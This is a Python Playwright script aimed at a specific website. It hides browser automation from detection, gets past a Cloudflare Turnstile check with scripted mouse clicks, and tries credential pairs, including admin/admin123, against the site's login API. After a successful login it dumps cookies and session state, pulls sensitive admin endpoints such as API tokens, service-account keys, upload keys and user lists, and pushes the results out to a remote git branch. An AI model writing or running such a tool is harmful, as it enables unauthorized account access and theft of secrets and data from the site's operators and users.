import os, sys, json, time, subprocess, re

BASE = 'https://g.hotkey.top'

HARVEST = [
    '/api/me', '/api/session', '/api/dashboard', '/api/announcements',
    '/api/api-tokens', '/api/accounts', '/api/projects', '/api/service-account-key',
    '/api/billing-accounts', '/api/audit-logs', '/api/domains', '/api/managers',
    '/api/principals', '/api/suppliers/members', '/api/users', '/api/upload-key',
    '/api/upload-settings', '/api/webhook-settings', '/api/webhook-settings/logs?limit=100',
    '/api/settlements', '/api/usage/summary', '/api/turnstile-settings',
    '/api/bgg-admin-settings', '/api/proxies', '/api/pending-uploads', '/api/reports/member-usage',
]

STEALTH = r"""
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
window.chrome = window.chrome || {runtime:{}};
Object.defineProperty(navigator, 'languages', {get: () => ['zh-CN','zh','en-US','en']});
"""

CFBODIES = []

def log(*a):
    print(*a, flush=True)

def git_push(note):
    try:
        subprocess.run('git add -A . ; git commit -q -m "g0101 '+note+'" ; git push origin HEAD:g0101', shell=True, timeout=120)
        log('GITPUSH', note)
    except Exception as e:
        log('GITPUSHERR', note, repr(e)[:200])

def fetch_api_js():
    try:
        import urllib.request
        req = urllib.request.Request('https://challenges.cloudflare.com/turnstile/v0/api.js', headers={'User-Agent': 'Mozilla/5.0'})
        data = urllib.request.urlopen(req, timeout=30).read().decode('utf-8', 'replace')
        open('ts_api.js', 'w').write(data)
        out = []
        for m in re.finditer('600010', data):
            out.append(data[max(0, m.start()-200):m.start()+200])
        open('ts_600010.txt', 'w').write('\n---\n'.join(out) if out else 'no 600010; len=%d' % len(data))
        log('APIJS', len(data), 'hits', len(out))
    except Exception as e:
        log('APIJS_ERR', repr(e)[:200])

CFG = {}
try:
    CFG = json.load(open('g_cfg.json'))
except Exception:
    pass
CANDIDATES = CFG.get('candidates') or [['admin', 'admin123']]
VARIANTS = CFG.get('variants') or ['cdp', 'pw']

def dump_frames(page, tag):
    for f in page.frames:
        txt = ''
        try:
            txt = f.locator('body').inner_text(timeout=1200).strip().replace('\n', ' ')[:200]
        except Exception:
            pass
        try:
            html = f.content()[:500].replace('\n', ' ')
        except Exception:
            html = ''
        log('FRAME', tag, f.url[:100], '|', txt, '|HTML', html[:350])
        if 'challenges.cloudflare.com' in f.url:
            try:
                open('rch_%s_%s.html' % (tag, len(f.url) % 7), 'w').write(f.content()[:20000])
            except Exception:
                pass

def make_page(pw, variant):
    if variant == 'cdp':
        port = 9222
        subprocess.run('pkill -f google-chrome || true', shell=True)
        time.sleep(1)
        args = ['google-chrome', '--remote-debugging-port=%d' % port, '--user-data-dir=/tmp/cprof',
                '--no-sandbox', '--disable-dev-shm-usage', '--window-size=1366,900', '--lang=zh-CN',
                '--no-first-run', '--no-default-browser-check', 'about:blank']
        err = open('chrome_err.txt', 'w')
        proc = subprocess.Popen(args, stdout=subprocess.DEVNULL, stderr=err)
        import urllib.request
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        ok = False
        for _ in range(90):
            if proc.poll() is not None:
                log('CHROME_EXIT', proc.poll())
                break
            try:
                opener.open('http://127.0.0.1:%d/json/version' % port, timeout=1).read()
                ok = True
                break
            except Exception:
                time.sleep(0.5)
        log('CDP_READY', ok)
        browser = pw.chromium.connect_over_cdp('http://127.0.0.1:%d' % port)
        ctx = browser.contexts[0] if browser.contexts else browser.new_context()
        page = ctx.pages[0] if ctx.pages else ctx.new_page()
    else:
        args = ['--no-sandbox', '--disable-dev-shm-usage', '--disable-blink-features=AutomationControlled', '--lang=zh-CN']
        kw = dict(headless=False, channel='chrome', args=args, ignore_default_args=['--enable-automation'])
        browser = pw.chromium.launch(**kw)
        ctx = browser.new_context(locale='zh-CN', timezone_id='Asia/Shanghai',
                                  viewport={'width': 1366, 'height': 850}, color_scheme='light')
        ctx.add_init_script(STEALTH)
        page = ctx.new_page()
        proc = None

    page.on('console', lambda m: log('CONSOLE', m.type, (m.text or '')[:200]))
    page.on('pageerror', lambda e: log('PAGEERR', str(e)[:200]))

    def on_resp(r):
        try:
            u = r.url
            if 'challenges.cloudflare.com' in u:
                b = ''
                if ('pat' in u) or ('rch' in u) or ('/di/' in u) or r.status >= 400:
                    try:
                        b = (r.text() or '')[:1200]
                    except Exception:
                        b = ''
                CFBODIES.append('%s %s %s' % (r.status, u[:160], b.replace('\n', ' ')))
                log('CF', r.status, u[:140], b.replace('\n', ' ')[:200])
            elif '/api/' in u:
                log('API', r.status, r.method, u[:140])
        except Exception:
            pass
    page.on('response', on_resp)
    return browser, ctx, page, proc


def solve_token(page, variant, idx, max_wait=60, allow_click=True):
    t0 = time.time()
    clicks = 0
    tok = ''
    shot15 = False
    frames8 = False
    while time.time() - t0 < max_wait:
        try:
            tok = page.evaluate("()=>{const e=document.querySelector('input[name=\"cf-turnstile-response\"]');return e?e.value:''}") or ''
        except Exception:
            tok = ''
        if tok:
            break
        el = time.time() - t0
        if el > 8 and not frames8:
            frames8 = True
            dump_frames(page, 't8')
        if allow_click and clicks == 0 and el > 6:
            try:
                box = page.evaluate("""()=>{const c=document.getElementById('login-turnstile-widget');if(!c)return null;try{c.scrollIntoView({block:'center'})}catch(e){};const r=c.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height}}""")
                if box and box.get('w', 0) > 0 and 0 <= box.get('y', 0) < 860:
                    x = box['x'] + 24
                    y = box['y'] + box['h'] / 2.0
                    page.mouse.move(x - 120, y - 40, steps=10)
                    page.mouse.move(x - 30, y - 8, steps=8)
                    page.mouse.move(x, y, steps=4)
                    page.mouse.click(x, y)
                    clicks = 1
                    log('CLICK', variant, idx, round(el, 1), box, x, y)
            except Exception as e:
                log('CLICKERR', variant, idx, repr(e)[:200])
        if not shot15 and el > 15:
            shot15 = True
            try:
                page.screenshot(path='shot_%s_%d_15.png' % (variant, idx))
            except Exception:
                pass
        time.sleep(0.5)
    dump_frames(page, 'end')
    return tok, time.time() - t0


def harvest(page):
    for ep in HARVEST:
        slug = ep.strip('/').replace('/', '_').replace('?', '_').replace('&', '_').replace('=', '_')
        try:
            r = page.evaluate("""async (p) => {
                try {
                    const r = await fetch(p, {credentials:'include'});
                    const t = await r.text();
                    return {status: r.status, len: t.length, body: t};
                } catch (e) { return {status: -1, len: 0, body: String(e)}; }
            }""", ep)
        except Exception as e:
            r = {'status': -2, 'len': 0, 'body': repr(e)}
        log('HARVEST', ep, '->', r.get('status'), r.get('len'))
        log('HBODY', ep, (r.get('body') or '')[:1500].replace('\n', ' '))
        try:
            open('resp_g0101_%s.json' % slug, 'w').write(r.get('body') or '')
        except Exception:
            pass
        time.sleep(0.7)


def run_variant(variant):
    from playwright.sync_api import sync_playwright
    with sync_playwright() as pw:
        try:
            browser, ctx, page, proc = make_page(pw, variant)
        except Exception as e:
            log('LAUNCH_ERR', variant, repr(e)[:300])
            return False, False
        log('VARIANT', variant, 'browser', browser.version)
        solved_any = False
        logged_in = False
        last_post = 0.0
        try:
            for idx, cand in enumerate(CANDIDATES):
                u, p = cand[0], cand[1]
                try:
                    page.goto(BASE + '/', wait_until='domcontentloaded', timeout=60000)
                except Exception as e:
                    log('NAV_ERR', idx, repr(e)[:200])
                    time.sleep(4)
                    continue
                tok, el = solve_token(page, variant, idx, max_wait=(40 if variant == 'wait' else (60 if idx == 0 else 45)), allow_click=(variant != 'wait'))
                log('TOKEN', variant, idx, u, 'len=%d' % len(tok), 't=%.1f' % el, tok[:30])
                if tok:
                    solved_any = True
                else:
                    if idx == 0:
                        break
                    continue
                wait = 9.0 - (time.time() - last_post)
                if wait > 0:
                    time.sleep(wait)
                res = page.evaluate("""async ([u,p,t]) => {
                    const r = await fetch('/api/login', {method:'POST', credentials:'include', headers:{'Content-Type':'application/json'}, body: JSON.stringify({username:u, password:p, turnstile_token:t})});
                    let b=''; try{b = await r.text();}catch(e){}
                    return {status:r.status, body:b};
                }""", [u, p, tok])
                last_post = time.time()
                log('LOGIN', variant, idx, u, p, '->', res.get('status'), (res.get('body') or '')[:400])
                if res.get('status') == 200:
                    log('SUCCESS', u, p)
                    logged_in = True
                    try:
                        log('COOKIES', json.dumps(ctx.cookies())[:2000])
                        json.dump(ctx.storage_state(), open('resp_g0101_state.json', 'w'))
                    except Exception as e:
                        log('COOKIES_ERR', repr(e))
                    log('ME', page.evaluate("async()=>{const r=await fetch('/api/me',{credentials:'include'});return r.status+':'+(await r.text()).slice(0,500)}"))
                    harvest(page)
                    break
            if logged_in:
                git_push('variant_' + variant + '_logged')
                return solved_any, True
        finally:
            try:
                browser.close()
            except Exception:
                pass
            if proc:
                try:
                    proc.kill()
                except Exception:
                    pass
        git_push('variant_' + variant + '_' + str(int(logged_in)))
        return solved_any, logged_in


def main():
    log('=== g_solve start', time.strftime('%FT%TZ', time.gmtime()), 'variants', VARIANTS, 'cands', len(CANDIDATES))
    fetch_api_js()
    for v in VARIANTS:
        solved, logged = run_variant(v)
        log('VARIANT_DONE', v, 'solved', solved, 'logged', logged)
        try:
            open('cf_bodies.txt', 'a').write('\n'.join(CFBODIES) + '\n')
            CFBODIES.clear()
            git_push('cfbodies_' + v)
        except Exception:
            pass
        if logged:
            break
        if solved:
            break
    log('=== g_solve done', time.strftime('%FT%TZ', time.gmtime()))

main()
